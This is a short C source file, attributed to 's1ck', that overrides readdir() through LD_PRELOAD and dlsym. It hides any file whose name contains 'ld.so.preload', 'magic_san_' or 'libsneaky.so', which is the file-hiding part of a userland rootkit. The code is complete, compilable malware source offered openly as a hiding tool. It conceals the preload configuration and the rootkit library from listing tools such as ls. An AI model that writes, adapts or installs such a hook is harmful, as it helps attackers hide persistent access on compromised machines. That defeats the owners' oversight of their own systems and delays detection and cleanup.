/*
 * Desc: hooks in readdir() to hide files (look into KEYS defined below)
 *
 * Author: s1ck
 *
 */

#include <dirent.h>
#include <string.h>
#include <dlfcn.h>

#define KEY1 "ld.so.preload"
#define KEY2 "magic_san_"
#define KEY3 "libsneaky.so"

struct dirent * (*old_readdir)(DIR *dirp) = NULL;

struct dirent *readdir(DIR *dirp){

	if (!old_readdir){
		old_readdir = dlsym(RTLD_NEXT,"readdir");
	}

	struct dirent* dir;

	while (dir = old_readdir(dirp)){
		if (!strstr(dir->d_name,KEY1) &&
		    !strstr(dir->d_name,KEY2) &&
	            !strstr(dir->d_name,KEY3))
		    break;
		// basically if we get a match, we continue else break and return
	}

	return dir;

}
